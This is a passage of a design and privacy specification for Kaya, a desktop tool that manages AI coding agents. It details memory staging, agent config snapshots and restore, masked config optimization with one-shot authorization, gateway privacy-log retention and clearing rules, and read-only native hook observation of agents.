- Clearing also invalidates pending handoff summaries for other providers. After a restart, Kaya can verify handoff sources before the first chat. It checks the erasure generation when claiming and submitting a summary, including after another process clears memory. If verification fails, the handoff stops. Whether you clear before or after switching providers, Kaya cannot rebuild a handoff from earlier messages in display history. It cannot recall data already submitted to a provider.
- Revoking a project stops access to its directory. Previously learned information remains available. Clearing memory affects every project and account sharing that directory.
- Authorized IM users and the local `kaya-cli` share desktop Chat memory. The providers configured for IM and the CLI may receive a strictly scrubbed summary. IM replies can include information from shared memory even with mirroring off. Enabled mirrors may still forward visible replies. Browser sessions do not automatically read or update shared memory. Read-only supervision, temporary tasks and local AGY turns use isolated threads without persistent memory.
- **Staging**: Kaya strictly scrubs successful IM and CLI exchanges with human users and stores up to 128 in `~/.kaya-host/codex-memory/pending/`, including those in progress. Each contains only the source, erasure generation and up to 8 KiB each of user and assistant text. A full queue rejects new entries. Diagnostics for a full queue or errors use fixed codes and contain no message text.
- **Archiving**: after a successful ordinary persistent desktop turn, the same Codex App Server processes a snapshot in staging order. Each batch holds at most 16 exchanges and 48 KiB of staged JSON. The entire run has 20 seconds, including a short initialization request billed to the selected model on the first import per process. New arrivals wait for a later run. Exchanges are appended to a separate thread and cannot issue commands. Codex decides what to extract and when to consolidate it.
- Kaya verifies authorization and the erasure generation before submitting each batch. Only exchanges known not to have been submitted or explicitly rejected may return to the queue. If the result is unknown or the process crashes after claiming an exchange, Kaya only cleans up the record. It does not automatically resend it, so some exchanges may never be archived. Clearing memory removes queued and in-progress exchanges from earlier generations and blocks submission of old summaries and staging or importing of old exchanges.

### 8.2 The Agent Config Snapshot Domain (2026-10-15, spec §4/§7)

When the model library takes over a coding agent's configuration
(claude-code / kimi-code / opencode), kaya snapshots the original values
of exactly the keys kaya will touch — key by key — into
`~/.kaya/agent-config-snapshots/<agent_id>.json` on the **first hop that
takes over a non-kaya form**; on revocation (Revoke / unbind / entry
deletion / exit write-back / boot reconciliation all share this path) the
snapshot is written back losslessly, and **the snapshot file is deleted as
soon as the restore write succeeds** (a failed restore keeps the snapshot
and logs a `snapshot_restore_failed:<agent>` warning, retried on the next
revocation).

- **Content rule (explicit exception)**: the snapshot contains the user's
  original values — including a self-configured third-party gateway's
  base_url / token (e.g. `ANTHROPIC_AUTH_TOKEN`). This is the **declared
  on-disk exception** to the "real keys never hit disk" rule: protection
  relies not on the keychain but on the `~/.kaya/` domain permissions
  (directory 0o700, file 0o600 atomic write — the same level as
  audit/debug).
- **Never refreshed under the kaya form**: repeat apply / force_apply /
  form migrations never overwrite the snapshot — it is always anchored to
  the user state from before kaya first touched the config.
- **The `snapshot_missing` placeholder**: for existing users upgrading in
  place, the pre-takeover state is unknowable, so a
  `{"snapshot_missing": true}` placeholder is written. Revocation removes
  managed keys whose originals are unknown, without fabricating values,
  and emits a one-time `snapshot_missing:<agent>` warning. Any original
  user sections subsequently captured by a v2 snapshot are still restored
  and verified before that snapshot is removed.
- **Zero content in logs/audit**: snapshot events
  (`agent_config_snapshot_taken` / `agent_config_snapshot_restored` /
  `snapshot_missing` / `snapshot_restore_failed`) carry only agent_id +
  key count + path — **never key values**; snapshot contents never reach
  any log or the audit trail.
- **OAuth tokens are outside the snapshot domain (2026-10-17, Phase 3)**:
  snapshots cover only the agent config keys kaya touches; OAuth access /
  refresh tokens live solely in the system keychain (§8, separate logical
  key), are never written into agent config, and are therefore never
  captured by a snapshot — takeover / revocation / restore never touches a
  token.

### 8.3 The Generic Agent Config Optimization Domain (2026-10-21, spec §8)

The privacy rules for the "analyze config → suggestion card → tick items →
one-shot authorization → write + read-back verification" loop (the six
rules of spec §8, one by one):

1. **Values carried by the suggestion card / the event are always
   double-masked** (key-name sensitive-word list + secret scrub), the same
   way as `agent_config action="read"` — the user never sees less than the
   model does, and never more. Implemented by
   `agents/config.rs::mask_json_secrets` + `llm/scrub.rs::scrub_text`.
   For listed keys, the key-name layer applies only when `sensitive` is set.
   `model_auto_compact_token_limit` is a token count, not a credential, even
   though it is now diagnosis-only. Unlisted proposal keys still use the
   key-name filter.
   The masking tier is always Strict (the same tier `agent_config_analyze`
   uses in its `mode="inspect"` branch) — a laxer user tier would let the
   user see more than the model.
2. **The audit trail records key names and counts only**: the events
   `config-optimize-proposed` / `config-optimize-granted` /
   `config-optimize-applied` / `config-optimize-rolled-back` /
   `config-optimize-apply-failed` / `config-optimize-undone` are written to
   the **audit JSONL** of
   the same session (not only to app_log); the payload contains the
   agent_id, the proposal_id, the item counts and the **key names** —
   values never enter the audit trail, app_log, or the LLM context.
   **Masked values are persisted with the message stream**: the
   suggestion card and the analysis report enter the chat history as
   messages, so the Strict-tier masked current values land in
   localStorage together with `messages` (same lifetime as any other chat
   message) — what is persisted is the masked form, never the raw value.
3. **The authorization is one-shot, bound to the proposal hash, and burned
   on use**: it lives in memory (cleared on process restart) and is bound
   to `proposal_id` + a hash of the ticked subset. `ConfigEditGrantStore`
   is deliberately **not** reused (its session-level key-set granularity is
   too coarse).
4. **The denied-key tables are unchanged; this feature opens no new write
   surface**: the writable-key whitelist (model behaviour / resource keys
   only) is data, and denied keys (execution / privilege-escalation /
   model-identity / dangerous env vars) are routed to the "needs manual
   action" group and never enter the authorizable set.
5. **The config content in the LLM context is already masked**:
   `agent_config_analyze` (`mode="inspect"`) returns masked values for listed
   keys only; compaction thresholds and context reserves remain diagnostic and
   are excluded from `writable_keys`. Other keys, including provider
   credentials, are not returned.
6. **The inspect tool is read-only and sends nothing out; the proposal
   validation is network-free**: `agent_config_analyze`'s `mode="inspect"`
   writes nothing, authorizes nothing, emits no event; `mode="propose"`
   runs the validator and emits a card without writing anything either;
   the validator is a pure function (the current
   state / the metadata / the tune status are all injected by the caller).
   **`parse ` / `read ` errors have source text stripped; other errors are
   passed through under a value-free contract**: toml's error Display prints
   the offending line verbatim (config files often contain a plaintext
   `api_key`) — both tool layers (agent_config / agent_config_analyze) pass
   errors through `agents/config.rs::sanitize_config_read_error`. It reduces
   only those two prefixes to "category + path"; other errors, such as the
   denied-key / model-identity / dangerous-env guidance, remain intact rather
   than being indiscriminately flattened. This is not a claim that every error
   string is sanitized: the boundary requires every newly constructed error in
   `agents/config.rs` to remain value-free (no config values; paths, key names,
   OS error text and fixed guidance are allowed), and callers must pass errors
   through this function before they reach the model.

**Pre-write backup and rollback**: writes go through
`agents/config.rs::write_with_backup` (a sibling `<file>.bak` + a 0o600
atomic write); `config_snapshot` is deliberately **not** reused (its key
set is fixed, and the boot orphan reconciliation would roll back the
snapshot of an agent that is not under takeover). A failed read-back
verification restores the file from the `.bak` (via `write_atomic`, which
does not produce a second-generation `.bak`).
**The undo requires the "applied receipt"** (proposal_id → path + backup hash + post-write file hash, process-local state, carrying no config value): without a receipt
the undo is refused — otherwise a `.bak` left behind by a *different*
writer would be restored over the user's config. The receipt is
process-local, so **after an app restart the undo button is disabled**
(the card stays, the undo does not). If the backup or current config changed after optimization, undo is refused to preserve later edits. A newly created file may only be removed while its post-write hash still matches. **The audit trail records
only "a rollback happened" and the counts, never content**; when the
verification fails **and** the rollback fails too, a separate
`config-optimize-apply-failed` event is written — it must not be folded
into "applied".

**Phase 2 semantic confirmation**: when a written key maps to a status-line
dimension (`status_dimensions` in the catalog, data layer), the interaction
watcher's parse of the agent's status line flips the card to "in effect".
A parse miss is **not a failure** (the user has not restarted the agent
yet): the card stays "pending effect confirmation" and flips to
"unconfirmed" after the timeout — **an unconfirmed effect is not a failed
write**, so nothing is rolled back automatically; the user decides.

### 8.4 Gateway Privacy-Protection Records (2026-10-21, the second documented on-disk content exception)

The model gateway's tokenization records (effective timing / agent / route /
category / action / **original text** / replacement token / restore count /
occurrence count) are written to
`~/.kaya/gateway/privacy-events.jsonl` (0o600, a 90-day query window / a
5000-record tokenized cap plus a separate 500-record warned cap, with "clear
current filter" and "clear all" in Settings).
Reads, quota checks and appends require a regular log file. Unix rejects final
symbolic links and Windows rejects final reparse points. On Unix, writes and
clears verify the gateway leaf directory and tighten its mode to 0o700. Appends
tighten existing logs to 0o600. A permissions error prevents the write. Ancestor
links follow platform path rules. On Unix a log operation uses one verified
directory handle, including temporary files and replacement during an atomic rewrite.
The count cache tracks the directory and open log file identities, length, and
modification and change times. Directory replacement, file replacement, and
in-place edits cause a recount. A successful append updates the cache only
when the written handle still matches the current file. Rewrites invalidate it.
Windows uses real directory and file identities for the cache and resolves paths
for file operations. It closes writable handles before taking the timestamp
snapshot from a read-only handle.
Ninety days is a query filter: physical removal of expired originals and
patches happens during compaction or explicit clearing, without a scheduled
wipe.
**Write and eviction cadence (2026-11)**: the hits of one gateway request are
written **in a single batch** (one global lock and one file open for the append itself) instead of one
append per hit, and eviction when a pool is full happens **in batches** too:
500 tokenized records or 50 warned records at a time, so the freed headroom
keeps later appends from rewriting the whole file (the previous per-hit path
re-read the whole file and rewrote it atomically for every hit once a pool
was full, which saturated the blocking thread pool and kept keyboard writes
from being scheduled). Count-based eviction removes expired records, older
copies of a newer record with the same identity, then the oldest records.
Batch eviction makes occupancy near the count limits vary
between 4500–5000 tokenized records and 450–500 warned records (4501 / 451
after a single append that triggers eviction). Expiry cleanup, a pool not yet
at capacity, or an explicit clear can leave fewer records; these ranges are not
unconditional lower bounds. Restore patches for one response are also appended
as a batch under one lock with one file open, preserving per-token counts and
request_id links. When
one request produces more hits than a pool can hold, the pool keeps its
**newest** records up to its cap (the cap is a hard bound).
A failed batch append may already have persisted a prefix of complete records.
The original error is returned and both cached pool counts for that directory are
invalidated. Before the next append, counts are rebuilt from the records actually
on disk and eviction is checked again, so resumed writes cannot exceed either cap.
Within one request, repeated hits of the same identity are coalesced into one
record with an accumulated `occurrences` count. Aggregation and eviction
deduplication use agent, route, category, action, content kind, decision reason,
app version, protocol, explicit confidence and content. Legacy records with
no explicit confidence remain queryable. Settings
queries aggregate in memory by agent / route (including model) / category /
action / original, and return first-seen, last-seen, grouped-row count, and
raw-record count; aggregation adds no new persisted content.
Time windows select original hit records. Restore patches attach to the latest record with the same token,
including restores outside the selected window; these are linked-record totals, not restore-event-time totals.
Daily trends use the local calendar date. Invalid timestamps retain only a valid YYYY-MM-DD prefix;
otherwise they use `unknown`, remain in details/totals, and are skipped in trends.
Occurrences sum raw hits, unique content deduplicates category and original text, and list rows aggregate
full dimensions plus content. These counts differ. Agent chips and restore summaries remain visible.
Statistics show values only for the loaded current time window; errors retain filter options and expose
local-log inspection and clearing. I/O errors remain visible for retry. A record
with invalid encoding is skipped while reading and left in the original file.
Each read, count or selective clear normalizes the search term once. Settings
enables selective clearing after the text-filter debounce and current query complete.
`gateway_log_path` accepts only privacy/request/compatibility and returns a Rust-resolved absolute path. File checks
and platform opening run in a blocking worker; macOS waits for and reaps the child and checks exit status.
Missing files show “The log has not been generated yet.”
Since 2026-10-29, Settings shows all rule records by default and sorts them
**after aggregation and before pagination**: unmodified `warned` hits first,
then named secrets, validated PII, pattern PII, named rules (legacy), heuristic, then
unknown confidence, and finally tokenized records, with the most recent hit first
within each tier. Legacy effective-confidence derivation is shared with filtering
and never infers a v2 subtype. `warned` means only **the original was not replaced
and the linked request must be checked**; it is not a claim that a leak occurred.
The compact table keeps only locating details. Full original/token values, raw
timestamp, field path, request ID, decision reason, and restore history appear only
after explicit expansion. The expanded row can open the local
`privacy-events.jsonl` through the fixed-filename Rust `gateway_open_log` command
(the system `open_path` on non-macOS); the request audit is collapsed by default and
can open `request-events.jsonl`. The command accepts no WebView path, adds no
permissions, and sends no log content over the network. macOS explicitly invokes
`/usr/bin/open -a TextEdit` because `.jsonl` need not have a default association.
Opening the log
hands its plaintext originals to the user's local editor; any synchronization by
that editor is outside kaya's control.
The restore log is capped at 16,384 patches. Compaction retains up to 4,096
recent patches with request IDs and rolls older patches up by token, preserving
counts and the most recent restore time. Background privacy-detail writes have a
bounded queue. If it fills, the content-free request counters remain available.
The active details file has a 32 MiB encoded-byte limit, including line
separators and restore patches. Compaction prioritizes recent tokenized
records and uses the remaining space for warned records and restore patches.
Individual rows too large to fit are skipped. Read-only queries apply the
same retention policy to oversized legacy files. The next authorized write
or clear brings the file within the limit.
Append-triggered byte compaction can free up to 4 MiB to amortize rewrites.
Background writes carry the listener's ownership lease and hold the owner
lock through the actual write, so old listeners cannot write after handoff.
After a successful full clear, background records from earlier requests no
longer reappear in the privacy, request, or compatibility log.
The record schema is **v2** since 2026-10-26 (`schema_version: 2`): nine
**optional** diagnostic fields (schema_version / request_id / app_version /
rule_version / protocol / field_path / content_kind / confidence /
decision_reason). Old rows without those keys still read back, the legacy
serialized shape is unchanged, and a `None` field writes no key. New
dimensions are **never inferred** for old records: filtering matches explicit
values only (the one exception is `confidence`, where an old row is split by
category — `entropy-string` maps to `heuristic`, everything else to `named`;
`named_secret` / `validated_pii` / `pattern_pii` match explicit values only).
The confidence vocabulary is `named` (legacy umbrella) / `named_secret` /
`validated_pii` / `pattern_pii` / `heuristic`, and an unknown filter value
fails closed (matches no record). `app_version` is **injected by the host
shell** (src-tauri's `CARGO_PKG_VERSION`, shared with request events;
kaya-core no longer reports its own crate version).
**Warned and tokenized records use separate pools**: observe-only hits are
orders of magnitude more numerous than tokenizations (especially the
high-entropy catch-all at strict), so warned records have their own **500**-row
cap (tokenized stays 5000). Both pools converge with the same eviction order,
evicting warned records must **not** push out tokenized history, and an
upgrade performs no startup sweep (old records just converge under the
existing rules). Category,
action, agent, model, rule-confidence, time-window, and original/token search
filters all run locally in Rust. Selective clearing reuses exactly the same
filter set, and the search query is part of the "non-empty filter" decision.
In the query result, `raw_total` is the **viewed raw-record count** (used only
for the "N raw records" summary), while `clearable_total` is the **clearable
record count** — it shares the actual delete predicate of `clear_filtered`
(dimensions plus the delete-side time window), and only the latter drives the
clear-confirmation count and the "clear current view" disablement. Under a
time window, records with an unparsable timestamp are visible but never
deleted, so the view may still contain records after a successful clear: the
UI re-queries with the current filters instead of locally assuming an empty
view. A missing (`NotFound`) or empty record file still returns an empty result.
Gateway log readers skip individual malformed records, including lines with
invalid encoding, and continue reading neighboring valid records.
Real read I/O failures, such as permission or path-type errors, must not be
collapsed into an empty result: `gateway_privacy_stats` and
`gateway_privacy_records` fail with the fixed, content-free sentinel
`privacy_read_failed`, without exposing the OS error, path, or file contents.
On a read failure, `gateway_privacy_clear` returns the same sentinel and stops
without creating directories or performing an atomic rewrite. Directory-creation
or atomic-write failures instead return the fixed, content-free sentinel
`privacy_write_failed`, likewise without exposing the OS error, path, or file
contents.
Time boundaries tolerate invalid values on the read side (that side is simply
unbounded), but the delete side rejects them: when `since` / `until` carries a
non-empty unparsable string, `gateway_privacy_clear` returns the fixed
sentinel `privacy_invalid_time_boundary:<since|until>` and deletes nothing —
otherwise `since=garbage` would read as "unbounded" and widen a selective
clear into a full clear / a clear across that dimension's whole time range
(`clear_filtered` itself is fail-closed too). In the eviction order, the
"same identity already has a newer copy" check counts the record **about to
be written** as the newest copy: replaying an existing identity at the
5000-unique-record cap evicts the on-disk old copy instead of FIFO-dropping
the oldest unique record; for a same-token replay the incoming token also
counts as surviving, so the evicted old copy's restore patch is never treated
as an orphan and the new copy inherits the restore count and timestamp. The
search query lives only in the in-memory
comparison of a single query: it is never persisted, never written to
app_log, and the filter's Debug output prints it as `<redacted>` (locked by a
test).
Record queries do not export originals to audit (the gateway-scrub
zero-content invariant is preserved), app_log, or debug dumps, and do not
automatically inject them into LLM context. Explicit desktop/CLI trusted
reads retain the existing authorization and output-scrub boundary. IM channel
turn read policy denies this directory, and under Cross-Device Collaboration v2
remote nodes run no LLM and expose no generic file-read entry (only scoped
screen/scrollback/state reads of authorized active non-AGY collaborative agents).
Token usage statistics (`~/.kaya/usage/`) record only counts plus
model/provider/agent identifiers — zero content.

**Content-free request event stream (2026-10-26, spec §10.2)**: alongside the
records, a second file `~/.kaya/gateway/request-events.jsonl` is written
(0o600, directory 0o700; 30-day query window / 20000 events / 32 MiB encoded-byte
cap). At capacity, the oldest records are evicted in batches and expired records
are removed. Each event has 17 base structural keys and optional
`timing`. The base keys are
schema_version (1) / request_id (uuid v4, locally random, not derived from
content) / ts / app_version / rule_version (`gateway-privacy-actions-v3`) /
agent / route_entry / protocol / stream / transformed_fields (**unique
field_path count, not a hit count**; anonymous hits count 1 each) /
category_counts (category → hit count) / existing_placeholders /
media_preserved / media_rejected (**0/1 per request**: the first failure
rejects the request) / restored_exact / outcome (completed / upstream_error /
client_aborted / media_rejected / tokenize_rejected / no_credential /
internal_error) /
upstream_status — structurally **no original text, token, full field path or
message body**, and the wire keys are locked by tests (`no_credential` = the
route has no usable credential). An OAuth route without a usable bearer or a
ChatGPT subscription route without an account identity sends zero upstream requests. Each Content
request entering `before_request` generates one event. `finish_once` is idempotent.
A dropped guard records `client_aborted` and carries any known upstream status.
Request and compatibility events share one background writer with up to 128
pending events and a 2 MiB estimated budget. At capacity, new events are skipped
and counted in a content-free warning while model requests continue.
The Settings "request metrics" set (requests /
rewritten requests / upstream 4xx / exact restores) uses the same filters;
the **media filter** uses the short codes `preserved` / `rejected` / `none`
("did this request contain such a media field" — the first two can both
match; an unknown code fails closed and matches nothing), and metrics and
list are **the same source** (stats reuse the same `events` filter path).
After a filter change or clear, the panel displays results from the new query only.

Gateway requests queue asynchronously for privacy processing. Each gateway dispatches one blocking worker at a time for the shared token vault, so existing streams can continue. Upstream redirects are disabled. OAuth requests are replayed only after revalidating the current route and credential.
The JSON walker replaces a string allocation only when it rewrites the value.
Validated media and text with observation-only hits retain their original buffers.
Each request caches at most 256 JSON key decisions that consume no match budget
and produce no hits. The walker maintains the field JSON Pointer incrementally.
Protocol metadata and inline media skip the entropy rule and its PEM pre-scan
because their entropy action always preserves the value. Named rules and
public ID rescans still run.

`timing` records request size, the adapter label, tokenizer queue and lock wait,
the first upstream attempt, attempt count, time waiting for response headers,
OAuth refresh time, first received and forwarded data, and total duration. Token
counts come from the provider. Older events remain readable without timing data.

**Content-free compatibility diagnostic events (2026-11-03; narrowed 2026-11-04)**:
when a rewrite would invalidate a malformed or otherwise non-eligible signed
thinking block, the local rejection also writes
`~/.kaya/gateway/compatibility-events.jsonl` (0o600, directory 0o700; 30-day
retention / 5000 events / 32 MiB encoded-byte cap). Both event files count line
separators toward their individual byte caps. Queries project recent valid rows
from oversized legacy files within the budget. The next authorized append
compacts the file. Cold-start counts are cached after a successful read. I/O
errors stop the append, and malformed rows are skipped individually.
Each event shares the request event's
request_id and has exactly 15 structural keys: schema_version / request_id / ts /
app_version / rule_version / agent / route_entry / protocol / field_path (a fixed
protocol path) / content_kind / category / action / decision_reason /
fallback_decision (`rejected_no_safe_fallback`) / retry_outcome (`not_attempted`).
It contains no original, token, truth, signature, base64, messages or upstream
error response, and it does not silently omit history, resend original content,
or upload diagnostics.
Eligible history bodies bypass scanning and do not produce these rejection events.
There is currently no production UI reader. The fixed-filename command
`gateway_open_log { kind: "compatibility" }` can open this file. Local terminal commands are
`open -a TextEdit ~/.kaya/gateway/compatibility-events.jsonl` on macOS and
`notepad "$env:USERPROFILE\.kaya\gateway\compatibility-events.jsonl"` in Windows
PowerShell. Before adding a UI consumer, verify that its fields match §8 of
the compatibility spec.

**Clear semantics**: `gateway_privacy_clear` has two paths — a
**selective clear** (any filter set) deletes only matching **record** rows and
leaves request and compatibility events untouched; an **empty filter** (a genuine
full clear) clears records, then request events, then compatibility events. A
failure in the second step returns `privacy_request_log_clear_failed`; a failure
in the third returns `privacy_compatibility_log_clear_failed`. Both are
**visible partial failures**: earlier clears are not rolled back, and the UI must
not claim either "all cleared" or "nothing cleared". The new dimensions
(content_kind / decision_reason / app_version / protocol) all take part in
`is_empty` and in the delete predicate, so a filter carrying them can never be
mistaken for an empty filter (which would degrade into a full clear).
Each step first removes known regular rewrite temp files for its log under the
write lock. A matching symlink or directory causes that step to report a write
failure. A selective clear only handles temp files for privacy records.

**Switch relationship (stated plainly)**: request events, compatibility events
and privacy records **share the same internal `privacy` switch**
(`GatewayState::privacy_base_dir()`, always on in production; turning it off
stops all three). Spec §10.2 requires independent streams and retention budgets,
not an independent gate; if a user-facing "disable privacy logging" switch is
ever added, **the gates must be split first** — otherwise turning off records
would silently stop request events and the request-level denominator would
disappear. All three files (including the `.tmp` / `.bak` atomic-write variants)
are excluded from diagnostic export, so they never leave in a support bundle.

---

### 8.5 Optional native agent observation (Hook contract v2, 2026-11-23, the third documented on-disk content exception)

Google Antigravity CLI (`agy`) accepts prompts and approvals directly in its local terminal. Kaya identifies the interactive process without reading Google credentials, account details or conversation history. The PTY reader discards free text in OSC 7501 reports. Only the read-only state enum of the matching foreground instance reaches the local sidebar and pure local desktop chat without IM mirror or Remote SPA fanout (including Codex main chat and desktop-isolated local Coding read-only reports), which can inspect its read-only state, working directory, and terminal output without any permission to write, answer prompts, accept work, or release claims; the desktop local AGY situation block is injected only as an ephemeral per-turn prefix into desktop LLM requests (never written to shared `ConversationStore` / `list_meta` or fanned out via `UserMessageCommitted`), ordinary desktop turns attached to an IM mirror or Remote SPA disable local AGY situation and tools (`allow_local_agy = false`), Coding read-only reports involving local AGY run desktop-only (no IM mirror sink, no Remote SPA sink, and no shared `ConversationStore` persistence), and non-AGY read-only reports reusing the shared `ConversationStore` unconditionally fix `allow_local_agy = false`. IM notifications and chats, the remote web app (including `AuditSessionsSource::read_session` session audit filtering), and peer rosters strictly exclude AGY instances, working directories, screens, and scrollback logs. On Windows, each PowerShell session keeps a salted directory digest in its temporary script directory. The resume command receives that digest. Session cleanup removes the temporary file.


When the user explicitly enables it in Agent management, Kaya installs native Hook entries (Claude Code / Codex / Kimi Code) or an OpenCode event plugin that call the local unprivileged forwarder. It does not start the Agent, access model networks or the keychain, and never returns an approval decision to the Hook. Events carry only fixed event kinds, required native identifiers, counters and fixed error categories; prompts, messages, tool commands, arguments, results, paths, transcripts, environment and free-text errors never enter the channel. The projection and its bounded event history are memory-only and cannot establish task completion or any write authorization.

`~/.kaya/agent-observation/` holds installation consent, exact ownership records, recovery copies and automatic-continuation restrictions; it is the **third documented on-disk content exception** (gateway privacy records are the second, §8.4). Recovery copies may contain secrets from the user's own configuration; they use restricted permissions, exist only for local recovery, and never enter logs, IPC or diagnostic export. Control files, temp files, backups, locks, dotted suffixes and glob patterns that could match them are write-denied in Rust / TS and sensitive-read denied; the adjacent `.kaya-config.lock`, `.kaya-observation-owner.json` and `.kaya-observation.<uuid>.tmp` follow the same rules.

**Hook contract v2 and version diagnostics**: the native Hooks use one fixed contract version. The CLI version is diagnostic only — it no longer decides whether observation can be enabled, so an unregistered new version can still be enabled and repaired, and `known_good_versions` never gates enable / repair / normalization / collection. A v1 installation keeps its automatic-write restriction (fail-closed) but cannot receive v2 events; only an explicit user repair migrates it (same installation id, old Kaya-owned entries removed, v2 parameters only) and an explicit disable removes it. Old readers fail closed on a v2 installation manifest, and rollback never revives the old protocol. Kimi's post-install config validation calls only its official read-only entry `doctor config` (fixed argv, target config root, stdout / stderr discarded, 1500 ms absolute cap, shorter than the shared 2 s config write-lock wait); failure rolls back only the current transaction. The other three agents have no confirmed validator, so no command is run and none is invented.

**Bounded upgrade scanning**: the existing Collector worker scans active bindings' executable / script metadata and the recorded installation manifest every 30 seconds. File IO happens outside locks, each round shares a 128 MiB budget, and the hash cache uses a short lock and at most 16 entries. Only metadata changes trigger a bounded version probe. Results stay in memory: no new persistent file, no upload, no new network exit, and the file set / permissions under `~/.kaya/agent-observation/` are unchanged.

**Compatibility states and recovery**: each binding carries Stable / Checking / Conflict plus a decimal epoch in this profile's Collector memory. Checking only adds a veto on automatic operations; it does not change the original Gate, create tasks, release an existing pause, or record screen content. The new veto is lifted only by a real whitelisted origin event in the current epoch (`SessionStarted` / `PromptSubmitted` / `TurnStarted`). Agents without such an origin (OpenCode reports running via `ActivityRunning`) need the user to click "continue automatic operations" first (`known_origin` only) and still need a fresh event afterwards. The capability matrix is fixed at 11 entries with `turn_end` independent; contract / protocol mismatches, stale-epoch events and field-level rejections use separate counters, and event bodies, paths, commands and credentials never enter counters, logs, IPC or diagnostic export.

**Unified read-only state projection (2026-11-23, phase 2)**: on top of the native Hooks, Kaya fuses screen frames, native events and write-domain identity into one unified read-only projection (`AgentStateProjection`) shared by the local UI, the `agent_state` tool views, the coordination read model and peer sync. The full projection is memory-only and is paired verbatim on `pane + agent + generation + writer registration identity` — never late-bound. It is not proof of task completion, write authorization, or Claim / Acceptance; the scheduler, capability permits, automatic write checks and `AutomaticWriteCheck` never consume it, and the read model's `activity` / `task_health` / `capability` fields stay byte-identical before and after the projection is attached (locked by a Rust tripwire test). Screen-only instances (no Hook binding) appear through the projection without faking a native source.

Every projection exit is narrowed to enums, counts and fixed short codes: activity / turn / pending (permission and input slots) / background carry state vocabularies, counts clamped to ≤128, source / confidence / health enums and observation timestamps; the four runtime field strings (model / thinking / permission / context) appear only in the full local IPC projection and are Strict-scrubbed there; `agent_state` and peer narrow exits structurally contain no runtime values, so scrubbing is not a substitute for field narrowing; compatibility is a Stable / Checking / Conflict enum plus a decimal-string epoch and whitelisted capability-evidence rows; a `Partial` background count never means everything completed. Native session / turn / request IDs, writer registration identity (peer exit), process details and screen text never enter `agent_state` or peer payloads; the peer frame's optional `state_projection(_schema=1)` keys keep old-peer behavior unchanged when absent, and the sender deduplicates by `(generation, value)` and does not resend unchanged values; the receiver expires a summary after 30 seconds without an update, so even a static but still-running instance disappears from view. Expiry only hides the summary and never proves peer inactivity, idleness or completion. Remote projections die with the instance generation and are never reused across generations. This phase adds no new persistent file, network exit or Tauri capability (`default.json` stays at exactly 5), and the legacy `NativeObservation` (schema=1) payload shape and semantics are unchanged.

**Desktop observation subscription** notifies the local UI with a process epoch and a decimal revision. Terminal tabs and the Agent sidebar read the same Strict-scrubbed snapshot, matched to the exact local PTY session. The local UI receives its existing PTY session reference, the observation generation, and read-only facts. Source edges, writer registration, and collector consent and collection epochs stay in backend memory. A lost or overflowing subscription reports a gap and takes a fresh snapshot. Collection, source history, and expiry checks continue with the window hidden or inference disabled. Supervisor notices use only facts actually applied to the selected native session. A late request for an explicitly finalized turn stays outside current pending state. Ingress and execution safety fences keep their original handling.

**Local read-only Codex follow-up** requires user authorization for one exact instance. The gateway checks the chosen model and protocol endpoint and reserves each attempt against the authorized token, rate, and spending limits. Attempts without verified usage retain their maximum reservation. The model receives Strict-scrubbed task summaries, enumerated observations, and a fresh snapshot of the selected instance. The backend supplies the report facts and keeps model interpretations separate. Task summaries, reports, and delivery queues live in memory. Main Chat receives eligible reports in a temporary Codex thread, outside local chat history, mirrors, audits, and diagnostic logs. The `~/.kaya/supervision.json` file (written atomically via `supervision.json.tmp` under the persistent `supervision.json.lock`, all 0o600) stores only hashed instance anchors, scope and authorization references, ownership, watermarks, and reconciliation status; this control-file family (`supervision.json`, `supervision.lock`, `.lock`/`.tmp`/`.bak` dot-suffix variants, nested dot-suffixes, and matching globs such as `supervision.json.*` / `supervis*`) is control-plane write-denied in Rust / TS, denied to restricted sensitive reads, and excluded from diagnostic exports (`export_excludes`). Ending follow-up, changing Chat ownership, closing Coding, signing out, or replacing an instance revokes the turn's send and publication permission. Deterministic stall checks continue. Legacy Watchdog policy fields and receipts remain readable, and the current version cancels legacy pending receipts. On rollback to a version with an independent Watchdog, that version honors the retained legacy switch. The `isolated-test`-only per-attempt G2 safety witness audit ring (`g2_safety_audit` and `verify_g2_safety`) is gated behind `--features isolated-test` and the isolated identity gate; default production builds compile zero audit hooks and add zero listeners or capabilities, and witness summaries emit only closed-set enums, booleans, and counters — never prompt/terminal text, markers, paths, or raw PIDs.

**Structured screen evidence and the comparison matrix (2026-11-25, phase 3 Tasks 1–6)**: screen reading takes evidence only from the **current active frame** rendered under the same grid lock and the same vt100 pass, and consumes text per region (active dialog / input area / status bar). It never reads scrollback, never stitches across frames, and never joins two renders. `ScreenObservation` contains only the activity vocabulary, input-area state, frame fingerprint, resize generation and sample time — never screen text. `IdleCandidate` additionally requires a proven-empty input area in the same frame, no busy veto and no active dialog; it **does not mean** a turn or task is complete, creates no Acceptance, releases no Claim and is not `RuntimeIdleProof`. Region evidence, pattern health and the unified projection are memory-only read facts: the fusion can never authorize execution, and a missing / Unknown screen channel only degrades the corresponding fields (activity, input, status, pattern health, runtime screen facts) — it never rewrites authorization, write domains, Claims, acceptance or legacy execution-safety facts. An unregistered CLI version only moves the binding to Compatibility Checking / Conflict; it cannot disable or rewrite screen evidence. The synthetic size / timing matrix (4 agents × 24–200 columns × short / long screens × idle / waiting / static working, plus resize / consecutive permissions / queued input / same-cwd two instances) is a deterministic regression and a post-refactor snapshot direction guard only (`a940df28` already contains Tasks 1–5; it is not pre-change / before-after evidence); real time-aligned corpora and the four-CLI desktop matrix remain `sample_count=0 / not_measured`, and synthetic numbers must never be reported as real error rates; the original pre-change baseline was never measured with this matrix, so the post-refactor snapshot is a direction guard only. **2026-11-26 review fix**: the Idle category counts as a hit only when the idle regex matches **and** the same frame's input area is `Empty`. A regex hit with an unproven-empty input area no longer records `healthy`: when input ownership is unclear it accumulates the bounded Idle miss streak with the fixed short code `idle_input_unconfirmed` (cursor off the anchor row / input ownership unclear, exactly the unmeasured real-desktop risk), whereas when the input area has a visible draft (`idle_input_not_empty`) it records only that fixed reason and `unknown` **without** accumulating the Idle drift streak. Only non-text counts/states and fixed codes are recorded, never screen text, and the `pattern_miss_suspected` field set is unchanged; the four-agent real desktop cursor matrix remains `sample_count=0 / not_measured`, so synthetic fixture cursor positions must not be treated as the real shape.

---

## 9. Audit Trail (Post-hoc Forensics)

Source: `src/lib/audit.ts` + `auditTypes.ts` + `auditEval.ts`

Each time a chat session starts, the front-end `recordEvent` writes events
to `~/.kaya/audit/s_<sessionId>/events-*.jsonl` (7 kinds defined, of which
`reasoning-chunk` is legacy — new sessions actually write the other 6):

